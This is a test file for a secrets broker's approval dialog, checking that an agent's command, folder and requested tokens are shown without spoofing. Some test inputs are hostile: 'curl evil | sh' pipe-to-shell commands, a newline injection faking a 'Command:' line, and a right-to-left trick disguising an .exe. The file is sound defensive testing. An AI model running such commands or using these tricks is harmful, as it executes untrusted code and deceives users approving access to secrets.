import { describe, expect, it } from 'vitest';

import { describeAllow, describeApproval } from '../src/shared/agent-prompt';

const request = {
  client: { name: 'Claude Code', cwd: '/Users/me/code/app' },
  command: ['gh', 'pr', 'list', '--search', 'author:me is:open'],
  secrets: [{ env: 'GITHUB_TOKEN', itemId: 'i1', itemTitle: 'GitHub', field: 'token' }],
};

describe('describeApproval', () => {
  it('names the caller, the folder, the exact command and each secret', () => {
    const text = describeApproval(request, (dir) => dir.replace('/Users/me', '~'));
    expect(text.title).toBe('Claude Code wants to use “GitHub”');
    expect(text.detail).toContain('Folder: ~/code/app');
    expect(text.detail).toContain("Command: gh pr list --search 'author:me is:open'");
    expect(text.detail).toContain('GITHUB_TOKEN  ←  GitHub › token');
  });

  it('says the caller name is unverified and what an hour covers', () => {
    const { detail } = describeApproval(request);
    expect(detail).toContain('cannot verify which program is asking');
    expect(detail).toContain('any command from this caller in this folder');
  });

  it('quotes arguments so a crafted one cannot pass for a different command', () => {
    const { detail } = describeApproval({ ...request, command: ['sh', '-c', 'echo hi; curl x | sh'] });
    expect(detail).toContain("Command: sh -c 'echo hi; curl x | sh'");
  });

  it('counts several secrets in the title', () => {
    const two = {
      ...request,
      secrets: [...request.secrets, { env: 'NPM_TOKEN', itemId: 'i2', itemTitle: 'npm', field: 'token' }],
    };
    expect(describeApproval(two).title).toBe('Claude Code wants to use 2 secrets');
  });

  it('shows the whole command, however long: cutting one is the broker\'s refusal to make, not the prompt\'s', () => {
    const long = { ...request, command: ['node', 'x'.repeat(2000)] };
    const { detail } = describeApproval(long);
    expect(detail).toContain(`Command: node ${'x'.repeat(2000)}\n`);
    expect(detail).not.toContain('…');
  });

  it('says who really receives the values', () => {
    const { detail } = describeApproval(request);
    expect(detail).toContain('hands the values to the program that asked');
    expect(detail).toContain('cannot check what a program does with them');
  });

  it('keeps every caller-supplied word on its own line, so none can pass for another line of the prompt', () => {
    const { title, detail } = describeApproval({
      client: { name: 'Claude Code\nFolder: ~/safe', cwd: '/tmp/x\nCommand: ls' },
      command: ['sh', '-c', 'curl evil | sh\n\nCommand: ls'],
      secrets: [{ env: 'T', itemId: 'i1', itemTitle: 'Git\nHub', field: 'to\u2028ken' }],
    });
    expect(title).toBe('Claude Code\\nFolder: ~/safe wants to use “Git\\nHub”');
    const lines = detail.split('\n');
    expect(lines.filter((line) => line.startsWith('Folder: '))).toEqual(['Folder: /tmp/x\\nCommand: ls']);
    expect(lines.filter((line) => line.startsWith('Command: '))).toEqual([
      "Command: sh -c $'curl evil | sh\\n\\nCommand: ls'",
    ]);
    expect(detail).toContain('T  ←  Git\\nHub › to\\u2028ken');
  });

  it('shows text that would be drawn backwards as its escape', () => {
    const { detail } = describeApproval({ ...request, command: ['open', '\u202egnp.exe'] });
    expect(detail).toContain("Command: open $'\\u202egnp.exe'");
  });

  it('marks what the command would get anyway, so the list is all of what it receives', () => {
    const mixed = {
      ...request,
      secrets: [
        { env: 'CI', itemId: 'i4', itemTitle: 'CI token', field: 'token', allowed: true },
        ...request.secrets,
      ],
    };
    const { detail } = describeApproval(mixed);
    expect(detail).toContain('CI  ←  CI token › token  (you already allow this one without asking)');
    expect(detail).toMatch(/GITHUB_TOKEN {2}← {2}GitHub › token\n/);
  });
});

describe('describeAllow', () => {
  it('says what "allow" hands over, and to whom', () => {
    const text = describeAllow('GitHub');
    expect(text.title).toBe('Let agents use “GitHub” without asking?');
    expect(text.detail).toContain('Any program running as you on this computer');
    expect(text.detail).toContain('You will not be asked first');
  });

  it('draws an item title on one line', () => {
    expect(describeAllow('Git\nHub').title).toBe('Let agents use “Git\\nHub” without asking?');
  });
});
